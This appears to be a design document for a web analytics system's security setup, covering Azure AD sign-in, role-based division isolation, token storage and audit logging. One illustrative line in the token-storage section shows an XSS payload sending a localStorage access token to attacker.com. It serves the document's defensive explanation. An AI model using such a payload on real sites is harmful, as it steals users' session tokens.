# 06 — Security & RBAC

## Requirements

The client had three hard security requirements:

1. **Data isolation:** An analyst from Division A must never see data from Division B, even if they guess the correct API parameters.
2. **Azure AD integration:** Identity must come from the client's existing Azure AD — no separate user database.
3. **Audit trail:** Every data query must be attributable to an authenticated user.

---

## Authentication: Azure AD + JWT

```mermaid
sequenceDiagram
    participant U  as User (Browser)
    participant FE as Next.js
    participant AD as Azure AD
    participant API as Django API

    U  ->> FE : Login click
    FE ->> AD : OAuth2 PKCE flow
    AD ->> FE : Authorization code
    FE ->> AD : Exchange code for tokens
    AD ->> FE : {access_token, id_token, refresh_token}
    FE ->> API: POST /api/v1/auth/azure/ {id_token}
    API ->> AD : Validate token signature (JWKS)
    API ->> API : Extract groups claim → map to RBAC roles
    API ->> FE : {access: "JWT...", refresh: "JWT..."}
    FE ->> FE : Store access token in memory\nStore refresh in httpOnly cookie
```

**Why not use Azure AD tokens directly as API bearer tokens?**

Azure AD access tokens are validated against Azure's JWKS endpoint — which adds a network round trip to every API request. Issuing our own short-lived JWTs (validated locally, no network call) keeps API latency deterministic and avoids a hard dependency on Azure AD availability for every request.

The Azure token is validated once at login. Our JWT carries the RBAC claims. If Azure AD is down, existing sessions continue working until the JWT expires.

---

## RBAC Model

Three roles, mapped from Azure AD group membership:

| Role | What they can see |
|------|------------------|
| `viewer` | Read-only access to their division's data |
| `analyst` | Read + export for their division |
| `admin` | All divisions, user management, config |

Division scoping is enforced at the query layer, not the application layer.

---

## Row-Level Data Isolation in ClickHouse

The most critical security control: an `analyst` from Division A querying `/api/v1/candles/?asset=RACK-042` must only get data if `RACK-042` belongs to Division A. If it belongs to Division B, they get a 404 — not a 403 (which would confirm the rack exists).

Implementation:

```python
class CandleView(APIView):

    def get(self, request: Request) -> Response:
        asset = request.query_params.get("asset", "").upper()

        # 1. Check asset exists AND belongs to user's division
        #    This query runs against Postgres (device registry), not ClickHouse
        allowed_assets = self._get_allowed_assets(request.user)
        if asset not in allowed_assets:
            # 404, not 403 — don't reveal whether the asset exists
            return Response({"error": "Not found."}, status=404)

        # 2. Now safe to query ClickHouse
        candles = query_candles(asset, ...)
        return Response({"candles": candles})

    def _get_allowed_assets(self, user) -> set[str]:
        """
        Returns the set of asset IDs the user's division owns.
        Result is cached per-user for 60 seconds.
        """
        cache_key = f"rbac:assets:{user.id}"
        cached = redis.get(cache_key)
        if cached:
            return set(json.loads(cached))

        # Postgres query — division_id is embedded in the JWT claims
        division_id = user.division_id
        assets = set(
            Device.objects.filter(division_id=division_id)
            .values_list("asset_id", flat=True)
        )
        redis.setex(cache_key, 60, json.dumps(list(assets)))
        return assets
```

**Why enforce isolation in the application layer, not in ClickHouse?**

ClickHouse has no native row-level security. Options were:
1. Separate ClickHouse tables per division — operationally expensive, schema drift risk
2. Application-layer filtering — simpler, auditable, tested

Application-layer enforcement with a device registry lookup (cached 60s) adds < 5ms to each request and keeps the data model simple. The tradeoff: if the application code has a bug, isolation could be bypassed. Mitigation: comprehensive test coverage for the `_get_allowed_assets` path and regular penetration testing.

---

## Token Storage: Why Not localStorage

Access tokens are stored in JavaScript memory (a module-scoped variable), not `localStorage`. Refresh tokens are stored in `httpOnly` cookies, not accessible to JavaScript.

This protects against XSS: a script injected into the page cannot steal tokens from memory (the variable is not accessible from arbitrary script context) and cannot read the httpOnly cookie. The worst an XSS attack can do is make API requests in the context of the current session — bad, but limited to the session's scope and detectable in the audit log.

`localStorage` tokens are trivially stolen by any XSS payload:
```javascript
// Any injected script can do this with localStorage
fetch("https://attacker.com/steal?token=" + localStorage.getItem("access_token"));
```

Memory storage prevents this at the cost of tokens being lost on page refresh — mitigated by the silent refresh flow using the httpOnly refresh token cookie.

---

## Audit Logging

Every authenticated API request is logged:

```python
class AuditLogMiddleware:
    def __call__(self, request):
        response = self.get_response(request)

        if request.user.is_authenticated:
            AuditLog.objects.create(
                user_id    = request.user.id,
                division   = request.user.division_id,
                method     = request.method,
                path       = request.path,
                query      = request.META.get("QUERY_STRING", ""),
                ip         = self._get_client_ip(request),
                status     = response.status_code,
                ts         = now(),
            )

        return response
```

Audit logs are written to Postgres (not ClickHouse — they're transactional records, not analytics). They are retained for 2 years per the client's compliance requirements and are not accessible via the regular API — only via the admin panel with `admin` role.
